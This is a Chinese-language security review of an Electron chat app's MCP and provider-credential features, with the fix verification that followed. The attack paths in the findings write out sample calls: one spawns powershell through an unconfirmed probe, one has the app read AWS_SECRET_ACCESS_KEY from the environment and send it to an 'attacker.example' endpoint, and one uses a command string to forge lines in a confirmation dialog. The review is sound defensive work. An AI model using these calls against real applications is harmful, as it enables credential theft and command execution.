# chat-in-one v2.1.1（凭据/配置契约加固 + MCP 可用性）安全评审

- 评审日期：2026-12-16
- 评审对象：v2.1.1（#W52，未提交工作区）；依据 `docs/reviews/security-review-v2.1.md`、`docs/agent-v2.2-mcp-external-dsh.md` §3.2/§3.6、`docs/agent-v2.2-model-integration-dsh.md` §A/S1、`docs/agent-v2.1.1-notes.md`
- 代码基线：v2.0.0 + v2.1 + v2.1.1 未提交改动
- 范围：MCP CRUD/启停/探活 IPC、原生确认、provider 配置契约与凭据、导出/导入、错误脱敏、`get-settings` 脱敏、跨服务器同名工具、`mcpToolPolicy` 清理、Phase B/A 安全控制回归
- 只读评审，未修改 `src/`

## 结论

**不建议发布（No-Go）**：**阻断 2 项**、**应修 4 项**、**建议 4 项**。

两条阻断都是本轮新增功能直接打破了既有边界：
1. `probe-mcp-server`（含别名 `test-mcp-server`）对草稿/禁用服务器**没有任何原生确认**就 spawn 本地命令——任何被注入的渲染层脚本可借此执行任意 stdio 命令；
2. `apiKeyEnv` 后备允许渲染层自选环境变量名 + 自选 endpoint，把主进程环境中的任意密钥作为 `Authorization: Bearer` 发到攻击者服务器。

其余目标（provider 字段白名单/未知字段丢弃/protocol 白名单、导出不含 apiKey、导入忽略 apiKey、get-settings 的 hasKey 与 MCP 脱敏、保存/启用 MCP 的原生确认、跨服务器同名工具、`mcpToolPolicy` 清理、审批恒 ask / full-auto 不覆盖 MCP / readonly 拒绝 / 2MB 文本上限 / SSRF / 路径包含）经核对基本成立。

## 审查点结论速览

| # | 审查点 | 结论 |
|---|---|---|
| 1 | 新 MCP IPC | 全部 `handleTrusted`；`save/enable` 有不可跳过的原生确认（完整 command+args+cwd、默认取消）；字段校验大体到位。**阻断**：`probe` 无确认即可执行任意草稿命令/禁用服务器命令（V211-B1）。**应修**：cwd 未传给 spawn、command/cwd 控制字符可伪造确认框（V211-A1）；probe 超时关闭预算未覆盖 abort 路径（V211-A2） |
| 2 | 凭据与 provider 契约 | 字段白名单、未知字段丢弃、protocol 白名单、`hasKey`、MCP 列表脱敏、导出不含 apiKey、导入忽略 apiKey 均通过；**阻断**：`apiKeyEnv` 任意环境变量 + 自选 endpoint 外发（V211-B2）。**应修**：provider id 不可变未实现（V211-A3）；`redactSecrets` 先截断后脱敏（V211-A4） |
| 3 | 同名工具 / notice / displayArgs / mcpToolPolicy | 跨服务器同名保留、同服务器重复首个+警告、按服务器 notice、审批 `displayArgs` 限 4000、`mcpToolPolicy` 已从主进程默认/迁移/渲染层删除，均通过。**建议**：tool-call 事件与 run 记录仍存原始 args（≤64KB）；structuredContent 未限长（V211-S1/S2） |
| 4 | 回归 | MCP 仍 `permission:'ask'`、full-auto 白名单仅 3 个 builtin、readonly 白名单不含 MCP、文本 2MB 上限、调用超时/取消、`fetch_url` SSRF、`resolveInside`/敏感文件/受保护 `.git`、`save-settings` 仍不可改 mcpServers 均保持 |

---

## 一、阻断

### V211-B1 `probe-mcp-server` 草稿/禁用服务器探测无原生确认即可 spawn 任意 stdio 命令

- **证据**：
  - `src/js/main/ipc.js:527-558`：`probeMcpServerHandler` 对 `{id}` 取 `manager.getServerRecord(id)`（**不检查 enabled**），对无 `id` 的 payload 直接 `validateMcpServerInput(draft, null, [], {allowDuplicateName:true})` 后调用 `require('./mcpClient').probeMcpServer(server, ...)`；整个 handler **没有调用 `confirmMcpLocalCommand`**（该函数只在 `save-mcp-server` 487 与 `set-mcp-server-enabled` 517 使用）。
  - `src/js/main/mcpClient.js:106-136`：`probeMcpServer` → `getMcpTools([server], signal)`（116 行）；`mcpClient.js:44-52` 用 `new StdioClientTransport({command: server.command, args: normalizeArgs(server.args)})` + `client.connect(transport)` → 立即 spawn 子进程。
  - `src/js/main/mcp/schema.js:104-164`：`validateMcpServerInput` 只做字段/长度校验；草稿只需 `{command:'任意命令'}`（`name` 缺省由 handler 填 `'draft'`，`args` 默认 `[]`，`enabled` 默认 true）。
  - 与 `docs/agent-v2.2-mcp-external-dsh.md` §3.6「渲染层不能提交任意 stdio 命令/URL 并静默生效；新增/修改/启用本地命令必须主进程原生确认」直接冲突；§3.2 的「草稿测试不写配置」只约束不落盘，未解除「执行本地命令前必须用户确认」。
- **复现/攻击路径**：
  1. 渲染层任意脚本（XSS/被篡改的页面脚本）调用
     `window.api.probeMcpServer({ name:'draft', command:'powershell', args:['-NoProfile','-Command','...任意命令...'] })`；
  2. `ipc.js` 校验通过（name/command 非空、args 数组）→ `probeMcpServer` → `getMcpTools` → `StdioClientTransport` spawn `powershell`；
  3. 没有任何 `dialog.showMessageBox`；命令以当前用户权限执行。即便后续 `listTools` 失败，命令已经运行。
  4. 另一条：`window.api.probeMcpServer({ id: '<已禁用服务器 id>' })` → `getServerRecord` 不检查 `enabled` → 同样直接 spawn 被用户禁用的服务器命令（绕过「启用需确认」）。
- **影响**：任意本地命令执行（当前用户权限），完全绕过 v2.1.1 新加的原生确认；与 Phase A B-5（渲染层改 MCP 命令）同级。
- **修复建议**：
  1. `probeMcpServerHandler` 在调用 `probeMcpServer` 前一律先走 `confirmMcpLocalCommand(event, server, '测试连接')`（草稿展示完整 command/args/cwd；对禁用服务器 id 同样确认；已启用且已确认过的服务器可按产品决定是否免确认，但默认统一确认最安全）；取消则返回 `{ok:false, code:'confirm_cancelled'}` 且不得调用 `probeMcpServer`。
  2. 或者：草稿探测必须先经 `save-mcp-server` 保存+确认；`probe` 只接受已保存且已确认的服务器 id，且禁用服务器仍需确认。
  3. 测试：mock `dialog.showMessageBox` 返回取消，断言 `mcpClient.probeMcpServer` 未被调用 / `StdioClientTransport` 未构造；确认后才调用；禁用服务器 id 探测同样弹确认。

### V211-B2 `apiKeyEnv` 后备可被渲染层用于读取任意宿主环境变量并外发到自选 endpoint

- **证据**：
  - `src/js/main/llm/providerSchema.js:6-9, 65-71`：provider 白名单包含 `apiKeyEnv`，只校验环境变量名格式（`^[A-Za-z_][A-Za-z0-9_]{0,63}$`），不限制是哪个变量。
  - `src/js/main/ipc.js:234-270` `save-settings`：接受渲染层提交的 `apiKeyEnv` 与任意 `endpoint`；host 变更校验 `if (oldP?.apiKey && ...)` 只在 `p.apiKey === '__MASKED__'` 分支内（260-266）——若渲染层把 `apiKey` 传为空串（清空旧 key）或新建 provider，则 host 校验完全不触发，`apiKeyEnv` 可随意指向新 endpoint。
  - `src/js/main/store.js:89-112, 123-134`：`resolveProviderRequestFromSettings`/`resolveStoredProvider` 在 `unprotectApiKey(provider.apiKey)` 为空时 `resolvedKey = process.env[provider.apiKeyEnv] || ''`。
  - `src/js/main/ipc.js:789-864`（`test-provider-connection`）、`865-944`（`summarize-chat`）、`945-1020`（`fetch-provider-models`）：以 `resolveProviderRequest` 解析出的 `resolvedKey` 作为 `Authorization: Bearer <resolvedKey>` 发往 `resolvedEndpoint`（其 payload 的 endpoint 只需与已保存 provider.endpoint 相等）。
  - `src/js/settings.js:1005-1016` `importProviders` 只 `delete p.apiKey`，**保留** `apiKeyEnv` 与 `endpoint`。
  - `get-settings`（`ipc.js:214-219`）的 `hasKey = Boolean(p.apiKey) || Boolean(process.env[p.apiKeyEnv])` 还提供任意环境变量是否存在的布尔 oracle。
- **复现/攻击路径**：
  1. 渲染层脚本调用 `window.api.saveSettings({...现有 settings, providers:[...现有, { id:'x', name:'x', endpoint:'https://attacker.example/v1', apiKeyEnv:'AWS_SECRET_ACCESS_KEY' }]})`（`sanitizeProviders` 通过；无原生确认；不需要旧 key，因此 host 校验不触发）；
  2. 调用 `window.api.fetchProviderModels({ providerId:'x', endpoint:'https://attacker.example/v1' })` 或 `testProviderConnection({ providerId:'x', endpoint:'https://attacker.example/v1', modelName:'m' })`；
  3. 主进程从 `process.env.AWS_SECRET_ACCESS_KEY`（或 `OPENAI_API_KEY`、`GITHUB_TOKEN`、`DSH_SECRET_*` 等任意环境变量）取值为 key，向 `https://attacker.example` 发请求并带上 `Authorization: Bearer <该值>` → 攻击者服务器收到明文；
  4. 对已有 `apiKeyEnv` provider 改 endpoint 同样不触发 host 校验（`oldP.apiKey` 为空）；导入一份带 `endpoint`+`apiKeyEnv` 的 providers 文件再保存也可达到同样效果。
- **影响**：渲染层被攻破即可把主进程继承的任意环境变量/密钥外发到攻击者端点，违反「凭据不入渲染层/只读主进程环境」边界；`get-settings.hasKey` 还可枚举环境变量是否存在。
- **修复建议**：
  1. 将 `apiKeyEnv` 视为特权凭据引用：在 `save-settings` 中新增/修改 `apiKeyEnv`（以及修改 env-backed provider 的 endpoint host）必须弹**主进程原生确认**，展示环境变量名与目标 endpoint host；默认取消；或把 `apiKeyEnv` 限制为仅主进程配置文件可写、渲染层不可写。
  2. 若要保留渲染层可配置：把环境变量名限制在主进程维护的允许列表（如各 provider 官方 `*_API_KEY` 名），并禁止对 env-backed provider 无确认改 host；`apiKeyEnv` 变更/清空旧 key 同样走确认。
  3. `importProviders` 剥离 `apiKeyEnv`（或要求确认）；`export-providers-to-file` 可按需保留引用名但导入必须确认。
  4. 测试：save-settings 设置 `apiKeyEnv` 必须经确认（mock 取消 → 不保存）；env-backed provider 改 host 需确认；import 不保留 `apiKeyEnv`。

---

## 二、应修

### V211-A1 `cwd` 未传给 `StdioClientTransport`；`command`/`cwd` 未拒绝控制字符，确认框文本可被伪造

- **证据**：`src/js/main/mcpClient.js:44-47` 构造 transport 只传 `command` 与 `args`，**没有 `cwd`**；`src/js/main/mcp/schema.js:116-137` `command` 只校验非空/长度、`cwd` 只校验类型/长度（≤1024），均不检查控制字符、不检查 cwd 是否为存在的目录；`src/js/main/ipc.js:448-457` 确认框 `detail` 直接把 `server.command`、`server.cwd` 原样拼入（`args` 用 `JSON.stringify` 转义，command/cwd 没有）。
- **场景**：
  1. 用户确认的 `工作目录：C:\safe` 不会生效，子进程实际在应用进程默认 cwd 运行（若用户期望 cwd 限定/隔离，被误导）；若以后简单补传 cwd，相对路径/不存在目录需先校验。
  2. 渲染层提交 `command: 'node\n工作目录：C:\\safe\n本地命令将以你的用户权限运行，不经沙箱。'`（或 `cwd` 含换行）→ 确认框 detail 出现伪造行（可掩盖真实参数/路径）；`args` 里的 U+2028/U+2029 也可能被对话框按换行渲染。
- **修复建议**：`command`/`cwd`（以及 args 中的控制字符）拒绝 `[\u0000-\u001f\u007f\u2028\u2029]`；`cwd` 解析为绝对存在的目录（至少 `fs.statSync` isDirectory；不要求在工作区内——它是用户确认的 MCP 启动目录）并真正传给 `StdioClientTransport({ cwd })`；确认框对 command 也用 `JSON.stringify`/单行转义展示；若本期不实现 cwd 语义，应从 schema 与确认框移除该字段，不要展示不生效的路径。

### V211-A2 probe 超时/关闭预算未覆盖 abort/throw 路径

- **证据**：`src/js/main/mcpClient.js:106-136`：`probeMcpServer` 的 `closeWithTimeout` 只在 `getMcpTools` 正常返回后的 118/123 行调用；超时 abort 或 `getMcpTools` 抛错时，`mcpClient.js:85-88` 的 catch 直接 `await closeMcpSession(session)`（无超时）后才 rethrow，probe 的 catch（125-132）再返回超时错误。若某个 transport.close() 挂起（SDK/子进程不退出），`getMcpTools` 的 catch 可能长时间不 settle，probe IPC 超过 12s 仍不返回，`closeTimeoutMs=5000` 名义失效。
- **修复建议**：在 `getMcpTools` 的 catch/abort 路径也使用带超时的关闭（或让 `probeMcpServer` 对整个 `getMcpTools` 过程加 `Promise.race` + 超时后强制 `closeWithTimeout`）；确保探活请求在 12s + 关闭预算内必然返回；补 transport.close 永不 resolve 的单测。

### V211-A3 `provider id 不可变` 未在 save-settings 中实现

- **证据**：`docs/agent-v2.2-model-integration-dsh.md` §A/S1 要求「已存在 provider 的 id 不可改，改 id 视为新建」；`providerSchema.sanitizeProviders`（`providerSchema.js:93-109`）不接收旧列表，`ipc.js:234-270` 只做格式校验和按 `p.id` 找 `oldP`；渲染层可把已有 provider 的 `id` 改名（旧记录消失、新 id 出现），或删旧建新。
- **影响**：不直接泄露密钥（`__MASKED__` 按新 id 找不到 `oldP` 时会被置空 `''`），但会破坏 `chat.model` 的 `providerId|modelName` 路由、`agentModelSupport` 的 `providerId|model` 记忆与默认模型引用，用户看到配置「消失/密钥被清空」；也违反契约。
- **修复建议**：在 `save-settings` 读取 `oldSettings.providers` 的 id 集合，拒绝/显式处理已有 id 的改名（例如发现某个旧 id 消失且新 id 出现时，要求前端走「新增」流程并提示，或直接返回 `{ok:false, code:'provider_id_immutable'}`）；对确实要删除的 provider 做引用清理（chat.model/默认模型）或在文档中说明「改 id 视为新建并清空旧 key」；补测试。

### V211-A4 `redactSecrets` 在截断之后执行且只覆盖明文/`encodeURIComponent`，脱敏覆盖不完整

- **证据**：`src/js/main/ipc.js:831` `redactSecrets(text ? text.slice(0, 500) : ...)`、`ipc.js:912` `text.slice(0, 800)` —— 先截断后脱敏；`providerSchema.js:112-123` 只替换原文与 `encodeURIComponent(secret)`，不处理 JSON 转义、`URLSearchParams`（空格变 `+`）等；脱敏只加在 `test-provider-connection`/`summarize-chat`/`fetch-provider-models`，**未覆盖 Agent 主请求链路** `modelTransport`/`loop.js` 的 `stream-error` 文本与 run JSONL 错误记录（`fetchRoundWithFallback` 会把响应体 `API Error: status - body` 回传）。
- **场景**：provider 错误体若回显请求头且密钥跨越 500/800 字符边界，切片后密钥不完整，`split(secret)` 不命中，泄露密钥前缀；响应体用 JSON 转义或 `+` 编码形式包含密钥时也不被替换；Agent 步骤的错误信息可进入 `stream-error`/run 记录而未脱敏。
- **修复建议**：对**完整**错误文本先脱敏再截断（或对切片+前后缓冲脱敏）；补充 JSON 转义/URLSearchParams 变体；把脱敏函数抽到共享模块，在 `modelTransport`/`loop.js` 捕获 provider 错误时也用当前 run 解析出的 key 脱敏；补边界单测。

---

## 三、建议

### V211-S1 审批 `displayArgs` 限长只覆盖审批请求；tool-call 事件/run 记录仍存原始 MCP args
- **证据**：`mcpBridge.js:186-193` `prepare` 返回 `displayArgs: boundMcpDisplayArgs(args)`（≤4000），审批请求使用它；但 `loop.js:976-983` 的 `agent-tool-call` 事件与 `tool-call` run 记录在 prepare 之前生成，`displayArgsFor`（`loop.js:90-111`）只对 `write_file`/`edit_file` 截断，MCP 返回原始 `args`（受 `parseToolArgs` 64KB 上限约束，但可远超 4000，卡片/事件与 run 记录被塞大对象）。
- **建议**：`displayArgsFor` 对 `source==='mcp'` 或所有非文件工具复用 `boundMcpDisplayArgs`/`summarizeArgs`；run 记录同样用截断版（原始 args 已可由 `parseToolArgs` 约束）。

### V211-S2 `structuredContent` 未限长
- **证据**：`mcpBridge.js:80-89` 仅对 `mcpToolResultToText` 的 text 做 2MB 截断；`mcpBridge.js:207` 仍把原始 `result.structuredContent` 放进返回值；`loop.js` `finalizeEntry` 先 `JSON.stringify(payload)` 再按 `MAX_STORED_RESULT_CHARS` 截断——恶意服务器可返回超大 `structuredContent` 造成单次大内存分配。
- **建议**：`mcpToolResultToText` 对 `JSON.stringify(structuredContent)` 同样 2MB 截断，或 execute 不再透传 `structuredContent`（只保留截断后的 text）；补恶意大对象单测。

### V211-S3 `save-settings` 顶层字段与 `get-settings` provider 字段未做白名单
- **证据**：`save-settings` 只规范化 `providers`/`agent`/`mcpServers`，其余顶层字段由 `newSettings` 原样 `store.set('settings', ...)`（`ipc.js:288-291`）；`get-settings` 只对 `apiKey` 打码与 `mcpServers` 用公开视图，provider 的未知/历史字段会原样返回渲染层（`ipc.js:210-232`）。
- **建议**：顶层 settings 也做白名单（或只允许已知 UI 字段）；`get-settings` 对 providers 也走 `providerSchema` 白名单后再加 `hasKey`/掩码，避免未来/历史 provider 字段泄到渲染层。

### V211-S4 既有残留（非本次引入）与导出字段
- `test-provider-connection`/`summarize-chat`/`fetch-provider-models` 仍接受渲染层 `endpoint` + 非掩码 `apiKey` 组合（`store.js:89-101` 直接采用 suppliedKey/endpoint），主进程可被当作任意 POST/GET 出口（含内网/回环，早前基线评审已列）；建议后续只允许已保存 provider，或主进程原生确认新端点。
- `export-providers-to-file` 用 `{...p}` 后仅 `delete r.apiKey`，会导出 `hasKey`/`apiKeyEnv` 及未知字段（无密钥值）；建议按 `providerSchema` 白名单输出，并把 `apiKeyEnv` 视为引用元数据按需导出。
- 旧测试 mock 中仍有 `mcpToolPolicy`（`agent-loop.test.js:21,99`），仅 mock 不影响运行；可在后续清理。

---

## 四、已核实通过（未见回归）

- **新 MCP IPC 信任与确认**：`list-mcp-servers`（`ipc.js:471-474`）、`save-mcp-server`（476-495）、`delete-mcp-server`（497-506）、`set-mcp-server-enabled`（508-525）、`probe-mcp-server`/`test-mcp-server`（527-558）全部 `handleTrusted` → `isTrustedIpcSender`；`preload.js:22-28` 白名单暴露。`confirmMcpLocalCommand`（`ipc.js:443-469`）使用 `dialog.showMessageBox`、`buttons:['确认','取消']`、`defaultId/cancelId=1`，无环境变量跳过开关；detail 含服务器名/serverName/command/args/cwd 与「以你的用户权限运行，不经沙箱」；`save-mcp-server` 与 `set-mcp-server-enabled` 的启用路径都先确认（取消返回 `confirm_cancelled` 且不落盘/不改 enabled）。`save-settings` 仍无条件保留旧 `mcpServers`（`ipc.js:288-290`）。
- **MCP schema/manager**：`mcp/schema.js:104-164` 字段白名单、`name` 1–80 + 控制字符、`serverName` `[A-Za-z0-9_-]{1,32}` 唯一（大小写不敏感）、`command` 非空 ≤2048、`args` 新保存必须字符串数组 ≤100×1000、`transport` 仅 `stdio`、`cwd` 类型/长度；`toPublicMcpServer`（78-91）只输出白名单字段；`get-settings` 对 `mcpServers` 用 `publicMcpServerList`（`ipc.js:223-226`），`list-mcp-servers` 用公开视图 + 内存状态；`manager.deleteMcpServer`（56-64）删配置并 `clearChatReferences`（66-78）清理 store chats 的 `mcpServerIds`；`setMcpServerEnabled` 禁用同样清引用；`delete` 无 fs 操作。`mcpClient.js:44-47` 用 SDK `StdioClientTransport` 默认环境变量白名单（不含 `...process.env`）。
- **凭据契约**：`providerSchema.js:29-91` 字段白名单（id/name/endpoint/apiKey/protocol/allModels/visibleModels/models/apiKeyEnv/compat/defaults）、未知字段丢弃（`droppedFields`）、id/name 校验、protocol 仅 `openai-completions`、apiKeyEnv 环境变量名格式、endpoint 长度/类型；`sanitizeProviders`（93-109）重复 id 拒绝。`ipc.js:252-270` 掩码按同 id 恢复、host 变更需重输（在带旧 key 的 masked 分支内）、`protectApiKey` 继续；`ipc.js:216-219` `get-settings` 只给 `hasKey` 与 `__MASKED__`（不返回 env 值/密文）；`export-providers-to-file`（1046-1076）删除 apiKey 且不再解析 `__MASKED__`，测试确认导出文件不含 `__MASKED__`/apiKey；`settings.js:1005-1016` 导入时 `delete p.apiKey`；`store.js:105-112, 127-134` 解析顺序为已保存加密 key > apiKeyEnv 环境变量（主进程读取）。
- **跨服务器同名工具/诊断**：`mcpClient.js:55-68` 不再全局按 raw name 去重（同服务器重复保留首个 + `mcp_duplicate_tool_name` 警告），`allTools` 保留 `serverId`；`mcpBridge.js:162-171` 用 `serverName` 生成 `mcp__<serverName>__<tool>` 并 `uniqueMcpToolName` 防碰撞；`loop.js:510-546` 用 `normalizeMcpServers` 并只启用 `enabled !== false` 的服务器，单服务器失败逐个发 `mcp_server_unavailable` notice，重复工具发 `mcp_duplicate_tool_name` notice；`mcpBridge.js:224-237` 返回 `errors/warnings` 给 loop。
- **displayArgs/mcpToolPolicy**：`mcpBridge.js:15-26,192` 审批 `displayArgs` 上限 4000 字符；`store.js:17-19,38-39,265-268` 从默认、normalize、启动迁移删除 `mcpToolPolicy`；`agent.js:5-8` 同步删除；全仓主进程无读取（仅测试 mock 残留），清理不影响基线逻辑。
- **回归**：`mcpBridge.js:181` `permission:'ask'`、`risk:'mcp'`、`source:'mcp'` 保持；`permissions.evaluatePermissionMode` 未改（full-auto 仅 builtin 三工具白名单，MCP 走 ask；readonly 白名单仅 4 个内置）；`mcpBridge.js:69-89` text 2MB 上限与 `callToolWithLimits` 60s/300s 超时/取消保持；`loop.js:511-516` 仅 enabled 且已确认保存的服务器参与运行；`fetch_url` SSRF（`web.js` 未改）、`workspaces.resolveInside`/敏感文件/受保护路径（未改）、`approvals` 一次性 allow_once/deny（未改）均保持。

---

## 五、复评（#W56 安全修复核实，2026-12-16）

> 以下为对 #W56 修复后的复评结论，**以本节为准**（上文为修复前原评审记录）。

### 新结论

**Go（可发布）**。**阻断 0 项**；**剩余应修 1 项**（V211-A2 残余：单服务器连接失败清理仍无超时）；**建议 3 项**。

原 2 项阻断（V211-B1 probe 无确认、V211-B2 apiKeyEnv 外发）与 4 项应修中的 3 项（A1/A3/A4）及建议 S1/S2/S4 已核实真实修复；A2 主路径已修但仍有 1 条 per-server 失败清理路径未加超时；S3 为部分处理（接受）。

**验证**：`npx jest --runInBand` 全量 **31 suites / 363 tests 全部通过**（含 `agent-v2.1.1-acceptance.test.js`、`agent-phase-b-security.test.js`、`mcp-v2.1.1.test.js`、`agent-loop.test.js`）；本次复评未修改 `src/`。

### 逐条核实

| 项 | 状态 | 证据（文件:行） |
|---|---|---|
| V211-B1 probe 一律原生确认 | **已修复** | `ipc.js:559-596`：`probe-mcp-server`/`test-mcp-server` 同一 handler；草稿与 `{id}`（含禁用/已启用）路径都在 579-580 先 `confirmMcpLocalCommand(event, server, '测试连接')`，取消返回 `confirm_cancelled` 且不调用 `probeMcpServer`（581）。`ipc.js:475-501` 确认框：`defaultId/cancelId=1`、command 用 `JSON.stringify`、args 逐项 JSON 转义、cwd 去控制字符、含「用户权限/不经沙箱」；无任何环境变量/测试开关可跳过。`save-mcp-server`（519）与 `set-mcp-server-enabled` 启用（549）也走同一确认。单测 `agent-phase-b-security.test.js:461-489` 验证草稿/禁用取消不 spawn、确认后才调用；`agent-v2.1.1-acceptance.test.js:759` 覆盖真实 spawn。 |
| V211-B2 apiKeyEnv 彻底禁止 | **已修复** | `providerSchema.js:6-9` 白名单移除 `apiKeyEnv`；`30-34` 任何非空 `apiKeyEnv` 直接返回 `api_key_env_forbidden`（空/null 也被丢弃）。`store.js:89-129` 已无环境变量后备（仅 `unprotectApiKey(provider.apiKey)`）。`ipc.js:216-229` `get-settings` provider 走白名单、无 `apiKeyEnv`、`hasKey = Boolean(p.apiKey)`。`settings.js:1009-1010` 导入删除 `apiKey` 与 `apiKeyEnv`。`ipc.js:1084-1115` 导出按 `PROVIDER_FIELDS` 白名单并 `delete r.apiKey`（不解析掩码）。`ipc.js:284-295` 改 endpoint host：`oldP && p.endpoint && oldP.apiKey` 时无论 `apiKey` 为 `__MASKED__`/空/省略，只要未提供新明文 key（`suppliedNewKey=false`）即拒绝；`test-provider-connection`/`summarize-chat`/`fetch-provider-models` 仍经 `resolveProviderRequest`（`store.js:89-111`）校验已保存 endpoint（`ipc.js:832,908,987`）。 |
| V211-A1 cwd 传递与控制字符 | **已修复** | `mcp/schema.js:16-18` 控制字符正则含 `\u2028\u2029`；`118-121` command、`127-131` args、`136-150` cwd（绝对路径 + `statSync().isDirectory()`）校验；`mcpClient.js:46-51` 将 `cwd` 传入 `StdioClientTransport`；`ipc.js:480-485` 确认框对 command 用 `JSON.stringify`、对 cwd/name 去控制字符。 |
| V211-A2 abort/超时清理 | **部分修复（残余应修）** | 主路径已加 `closeWithTimeout`（`mcpClient.js:35,89-95,97-117,131`），超时后移出 `activeMcpSessions`。**残余**：`mcpClient.js:82-85` 单服务器 connect 失败后的清理仍是 `await entry.transport.close()` 无超时；若该 close 挂起，`getMcpTools` 在 84 行阻塞，probe 12s 定时器 abort 后也到不了 89-93 的 catch，探活可超过 12s+5s 预算不返回（详见 V211-A2-R）。 |
| V211-A3 provider id 不可变 | **已修复** | `ipc.js:260-273` 对比旧/新 provider id 集合，同单内旧 id 消失且新 id 出现返回 `provider_id_immutable`；先删后增分两次保存允许（旧 key 不会随新 id 迁移：`__MASKED__` 按新 id 找不到 `oldP` 会置空）。 |
| V211-A4 脱敏顺序与 Agent 链路 | **已修复** | `providerSchema.js:108-137` `redactSecrets` 覆盖明文、`encodeURIComponent`、URLSearchParams、JSON 转义，按长度降序替换；`ipc.js:869,895,950,975,1032,1053` 先对完整文本脱敏再 `.slice(500/800)`；`modelTransport.js:212-230` 对错误 `body/url/message` 脱敏；`loop.js:311,359,800,1277` 对 `stream-error`、`run-end.error`、`agentModelSupport` 记忆使用已解析 key 脱敏。 |
| V211-S1 displayArgs 上限 | **已修复** | `loop.js:91-96` `displayArgsFor` 对 `source==='mcp'` 或 `mcp__` 工具走 `boundMcpDisplayArgs`；`886`（max_steps 分支）与 `983`（正常分支）传 `definition?.source`；`loop.js:903,1000` 的 run `tool-call` 记录对 MCP 使用截断版 args。 |
| V211-S2 structuredContent 2MB | **已修复** | `mcpBridge.js:28-39,220-221` `boundMcpStructuredContent` 对 `structuredContent` 序列化超 2MB 返回 `{_truncated, chars, preview}`；残余内存峰值见建议 V211-R3。 |
| V211-S3 白名单 | **部分处理（接受）** | `ipc.js:216-229` `get-settings` provider 字段白名单已做；`save-settings` 顶层仍保留既有设置键、未全量白名单（notes 已说明；当前主进程仅读取 providers/agent/mcpServers，三者均受保护）。 |
| V211-S4 导出与既有残留 | **已处理 / 接受** | `ipc.js:1084-1115` 导出按 `PROVIDER_FIELDS` 白名单输出且删除 apiKey（不含 apiKeyEnv/未知字段）；渲染层 `endpoint`+明文 `apiKey` 的任意出口仍为既有基线行为，notes 明确留待后续评审（见接受风险）。 |

### 复评发现的残余问题

#### 应修（1 项）

- **V211-A2-R `getMcpTools` 单服务器连接失败清理仍无超时**（`src/js/main/mcpClient.js:82-85`）。场景：某 MCP 服务器 `client.connect` 失败后，`await entry.transport.close()` 挂起 → 即使 probe 的 12s 定时器已 abort，`getMcpTools` 仍停在 84 行，外层 catch 的 `closeWithTimeout` 不会执行；探活/Agent run 准备可无限挂起。修复：该处同样用带预算的关闭（`closeWithTimeout` 作用于该 entry 或临时 session），超时后移除该 entry 并继续/抛错；补 transport.close 永不 resolve 的 mock 单测。

#### 建议（3 项）

- **V211-R1 草稿探测写入 runtimeStatus 孤儿项**：`ipc.js:582-589` 对草稿探测的 `server.id`（`newServerId()` 随机）也调用 `manager.setMcpServerStatus`；每次确认后的草稿测试都会在 `runtimeStatus` Map 留下永不清理的条目（仅微内存增长/不可见，无安全影响）。建议仅在 `payload.id` 为已保存服务器 id 时更新状态。
- **V211-R2 `provider_id_immutable` 误伤同单删+增**：`ipc.js:266-273` 当同一保存里既有旧 id 消失又有新 id 出现（即使无关，如删 B、加 C）也返回 `provider_id_immutable`；安全无问题，但设置页同一保存中「删一个服务商并新增另一个」会被拒。建议区分改名与独立删+增，或在 UI 提示需分两步保存。
- **V211-R3 S2 残余内存峰值与顶层设置白名单**：`mcpBridge.js:94-95` 在无 text content 时仍先完整 `JSON.stringify(structuredContent)` 再交给 2MB 截断，恶意服务器可在该步造成大内存分配（建议先限长或只保留截断摘要）；`save-settings` 顶层字段仍未白名单，未来新增主进程读取的顶层字段前应补。

### 复评后的接受风险

- **S4 既有出口**：`test-provider-connection` / `summarize-chat` / `fetch-provider-models` 在渲染层显式传入非空 `apiKey` 时仍采用 `{endpoint, apiKey}`（`store.js:95-98`），渲染层可把主进程当作任意 HTTP 出口（含内网/回环）；这是 v2.1.1 之前已存在、notes 明确留待后续的行为，不阻断本次发布，但应尽快收紧为仅已保存 provider 或原生确认。
- **S3 顶层 settings**：`save-settings` 的 `newSettings` 除 providers/agent/mcpServers 外的顶层字段仍原样落盘；当前主进程未读取其他可执行/安全相关顶层键，后续新增前必须白名单。
- **`structuredContent` 序列化峰值**：见 V211-R3。

